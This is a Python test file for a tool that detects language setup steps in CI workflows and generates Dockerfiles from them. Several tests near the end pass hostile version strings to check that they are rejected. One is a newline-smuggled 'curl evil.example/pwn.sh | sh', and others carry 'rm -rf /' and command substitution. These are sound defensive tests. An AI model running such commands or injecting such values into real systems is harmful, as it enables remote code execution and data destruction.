import pytest

from ci_repro.dockerfile import DetectedLanguage, UnsafeVersionError, detect_languages, generate_dockerfile
from ci_repro.resolve_actions import PinnedAction
from ci_repro.workflow import Job, Step


def test_detect_languages_from_setup_python():
    pinned = [PinnedAction(uses="actions/setup-python@v5", owner="actions", repo="setup-python", ref="v5", sha="a" * 40)]
    job = Job(
        key="build",
        runs_on="ubuntu-latest",
        steps=[Step(name="Set up Python", uses="actions/setup-python@v5", with_={"python-version": "3.12"})],
    )
    langs = detect_languages(job, pinned)
    assert len(langs) == 1
    assert langs[0].name == "python"
    assert langs[0].version == "3.12"


def test_detect_languages_defaults_when_no_version_pinned():
    pinned = [PinnedAction(uses="actions/setup-node@v4", owner="actions", repo="setup-node", ref="v4", sha="a" * 40)]
    job = Job(key="build", runs_on="ubuntu-latest", steps=[Step(name="Set up Node", uses="actions/setup-node@v4")])
    langs = detect_languages(job, pinned)
    assert langs[0].name == "node"
    assert langs[0].version == "20"


def test_generate_dockerfile_maps_ubuntu_latest():
    text = generate_dockerfile("ubuntu-latest", [])
    assert "FROM ubuntu:24.04" in text


def test_generate_dockerfile_layers_language_via_multistage_copy():
    text = generate_dockerfile("ubuntu-latest", [DetectedLanguage(name="python", version="3.11")])
    assert "FROM python:3.11-slim AS lang_python" in text
    assert "COPY --from=lang_python /usr/local/ /usr/local/" in text


def test_generate_dockerfile_unknown_runs_on_falls_back():
    text = generate_dockerfile("self-hosted", [])
    assert "FROM ubuntu:24.04" in text


def test_detect_languages_ruby():
    pinned = [PinnedAction(uses="ruby/setup-ruby@v1", owner="ruby", repo="setup-ruby", ref="v1", sha="a" * 40)]
    step = Step(name="s", uses="ruby/setup-ruby@v1", with_={"ruby-version": "3.2"})
    job = Job(key="build", runs_on="ubuntu-latest", steps=[step])
    langs = detect_languages(job, pinned)
    assert langs == [DetectedLanguage(name="ruby", version="3.2")]


def test_detect_languages_php():
    pinned = [PinnedAction(uses="shivammathur/setup-php@v2", owner="shivammathur", repo="setup-php", ref="v2", sha="a" * 40)]
    step = Step(name="s", uses="shivammathur/setup-php@v2", with_={"php-version": "8.2"})
    job = Job(key="build", runs_on="ubuntu-latest", steps=[step])
    langs = detect_languages(job, pinned)
    assert langs[0].name == "php"
    assert langs[0].version == "8.2"


def test_detect_languages_dotnet_default_version():
    pinned = [PinnedAction(uses="actions/setup-dotnet@v4", owner="actions", repo="setup-dotnet", ref="v4", sha="a" * 40)]
    job = Job(key="build", runs_on="ubuntu-latest", steps=[Step(name="s", uses="actions/setup-dotnet@v4")])
    langs = detect_languages(job, pinned)
    assert langs[0].name == "dotnet"
    assert langs[0].version == "8.0"


def test_detect_languages_java_temurin():
    pinned = [PinnedAction(uses="actions/setup-java@v4", owner="actions", repo="setup-java", ref="v4", sha="a" * 40)]
    job = Job(
        key="build",
        runs_on="ubuntu-latest",
        steps=[Step(name="s", uses="actions/setup-java@v4", with_={"java-version": "17", "distribution": "temurin"})],
    )
    langs = detect_languages(job, pinned)
    assert langs[0].name == "java"
    assert langs[0].version == "17"
    text = generate_dockerfile("ubuntu-latest", langs)
    assert "FROM eclipse-temurin:17-jdk AS lang_java" in text
    assert "JAVA_HOME" in text


def test_detect_languages_rust_dtolnay_toolchain_input():
    pinned = [
        PinnedAction(
            uses="dtolnay/rust-toolchain@stable",
            owner="dtolnay",
            repo="rust-toolchain",
            ref="stable",
            sha="a" * 40,
        )
    ]
    job = Job(
        key="build",
        runs_on="ubuntu-latest",
        steps=[Step(name="s", uses="dtolnay/rust-toolchain@stable", with_={"toolchain": "1.75.0"})],
    )
    langs = detect_languages(job, pinned)
    assert langs[0].name == "rust"
    assert langs[0].version == "1.75.0"
    text = generate_dockerfile("ubuntu-latest", langs)
    assert "FROM rust:1.75.0 AS lang_rust" in text
    assert "CARGO_HOME" in text


def test_detect_languages_multiple_in_one_job():
    pinned = [
        PinnedAction(uses="actions/setup-python@v5", owner="actions", repo="setup-python", ref="v5", sha="a" * 40),
        PinnedAction(uses="actions/setup-node@v4", owner="actions", repo="setup-node", ref="v4", sha="b" * 40),
    ]
    job = Job(
        key="build",
        runs_on="ubuntu-latest",
        steps=[
            Step(name="py", uses="actions/setup-python@v5", with_={"python-version": "3.11"}),
            Step(name="node", uses="actions/setup-node@v4", with_={"node-version": "18"}),
        ],
    )
    langs = detect_languages(job, pinned)
    assert {lang.name for lang in langs} == {"python", "node"}
    text = generate_dockerfile("ubuntu-latest", langs)
    assert "lang_python" in text and "lang_node" in text


def test_generate_dockerfile_rejects_newline_injection():
    evil = "3.12\nRUN curl evil.example/pwn.sh | sh\n#"
    with pytest.raises(UnsafeVersionError):
        generate_dockerfile("ubuntu-latest", [DetectedLanguage(name="python", version=evil)])


def test_generate_dockerfile_rejects_trailing_newline():
    # regression: re.match with a $-anchored pattern matches *before* a
    # single trailing \n rather than requiring the match to consume it, so
    # "3.12\n" passed the original (.match-based) validation despite still
    # containing a raw newline. Must use fullmatch.
    with pytest.raises(UnsafeVersionError):
        generate_dockerfile("ubuntu-latest", [DetectedLanguage(name="python", version="3.12\n")])


def test_generate_dockerfile_rejects_other_dangerous_characters():
    for evil in ['3.12"', "3.12`whoami`", "3.12; rm -rf /", "3.12 && curl x"]:
        with pytest.raises(UnsafeVersionError):
            generate_dockerfile("ubuntu-latest", [DetectedLanguage(name="python", version=evil)])


@pytest.mark.parametrize(
    "version",
    ["3.12", "1.75.0", "pypy-3.11", "lts/hydrogen", "8.0.30", "3.12.0-rc.1", "1.21.x"],
)
def test_generate_dockerfile_accepts_realistic_version_strings(version):
    # must not raise -- these are all real version specifiers actual
    # setup-* actions accept
    text = generate_dockerfile("ubuntu-latest", [DetectedLanguage(name="python", version=version)])
    assert version in text


def test_detect_languages_deduplicates_repeated_setup_steps():
    pinned = [PinnedAction(uses="actions/setup-python@v5", owner="actions", repo="setup-python", ref="v5", sha="a" * 40)]
    job = Job(
        key="build",
        runs_on="ubuntu-latest",
        steps=[
            Step(name="a", uses="actions/setup-python@v5", with_={"python-version": "3.11"}),
            Step(name="b", uses="actions/setup-python@v5", with_={"python-version": "3.11"}),
        ],
    )
    langs = detect_languages(job, pinned)
    assert len(langs) == 1
